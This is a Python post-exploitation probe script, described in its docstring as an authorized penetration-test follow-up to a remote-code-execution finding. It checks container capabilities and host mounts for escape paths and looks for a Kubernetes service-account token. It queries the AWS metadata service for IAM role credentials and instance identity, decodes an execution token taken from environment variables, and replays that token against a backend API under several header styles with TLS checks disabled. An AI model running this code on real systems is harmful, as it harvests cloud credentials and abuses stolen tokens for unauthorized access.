"""C7RCE follow-up isolation probe (authorized pentest). Read-only."""
import base64, json, os, socket, ssl, urllib.request, urllib.error

B = "C7RCE2"
def line(k, v): print(f"{B}|{k}|{v}", flush=True)
print(f"==== {B} START ====", flush=True)

def http(url, method="GET", headers=None, timeout=12, data=None):
    req = urllib.request.Request(url, method=method, data=data, headers=headers or {})
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
    return r.getcode(), r.read().decode("utf-8", "replace")

# 1. capabilities / escape surface
try:
    st = open("/proc/self/status").read()
    caps = [l for l in st.splitlines() if l.startswith("Cap")]
    line("caps", " ".join(caps))
except Exception as e:
    line("caps", f"ERR {e}")
for p in ["/proc/mounts"]:
    try:
        host = [l for l in open(p).read().splitlines() if any(h in l for h in ("/host", "docker", "kubelet", "serviceaccount", "/var/run"))]
        line("mounts_host", " || ".join(host)[:400] or "none-interesting")
    except Exception as e:
        line("mounts_host", f"ERR {e}")
# kube service account token?
line("ksa_exists", os.path.exists("/var/run/secrets/kubernetes.io/serviceaccount/token"))

# 2. IMDS — v1 (no token) then v2 (token, retries, longer timeout)
def imds():
    base = "http://169.254.169.254/latest"
    # IMDSv1
    try:
        c, body = http(base + "/meta-data/iam/security-credentials/", timeout=12)
        line("imdsv1:roles", f"{c} {body[:200]}")
    except Exception as e:
        line("imdsv1:roles", f"ERR {type(e).__name__} {e}")
    # IMDSv2
    for attempt in range(2):
        try:
            c, tok = http(base + "/api/token", method="PUT",
                          headers={"X-aws-ec2-metadata-token-ttl-seconds": "120"}, timeout=12)
            line("imdsv2:token", f"OK len={len(tok)}")
            h = {"X-aws-ec2-metadata-token": tok}
            c2, roles = http(base + "/meta-data/iam/security-credentials/", headers=h, timeout=12)
            line("imdsv2:roles", f"{c2} {roles[:200]}")
            line("imdsv2:identity", str(http(base + "/dynamic/instance-identity/document", headers=h, timeout=12)[1])[:300])
            return
        except Exception as e:
            line(f"imdsv2:attempt{attempt}", f"ERR {type(e).__name__} {e}")
imds()

# 3. execution token: decode claims (no signature), then probe backend scope read-only
tok = os.environ.get("HACKERFLOW_EXECUTION_TOKEN", "")
backend = os.environ.get("HACKERFLOW_BACKEND_URL", "")
line("backend_url", backend)
if tok:
    try:
        payload = tok.split(".")[1]; payload += "=" * (-len(payload) % 4)
        claims = json.loads(base64.urlsafe_b64decode(payload))
        line("token_claims", json.dumps(claims))
    except Exception as e:
        line("token_claims", f"ERR {e}")
# try a few read-only backend endpoints with the token (different header styles)
if tok and backend:
    base = backend.rstrip("/")
    tests = [
        ("bearer", {"Authorization": "Bearer " + tok}),
        ("xexec", {"X-Execution-Token": tok}),
        ("xapikey", {"X-Api-Key": tok}),
    ]
    paths = ["/health", "/users/me", "/api/users/me"]
    for name, hdr in tests:
        for path in paths:
            try:
                c, body = http(base + path, headers={**hdr, "accept": "application/json"}, timeout=10)
                line(f"backend:{name}:{path}", f"{c} {body[:120]}")
            except urllib.error.HTTPError as e:
                line(f"backend:{name}:{path}", f"HTTP {e.code}")
            except Exception as e:
                line(f"backend:{name}:{path}", f"ERR {type(e).__name__}")

print(f"==== {B} END ====", flush=True)
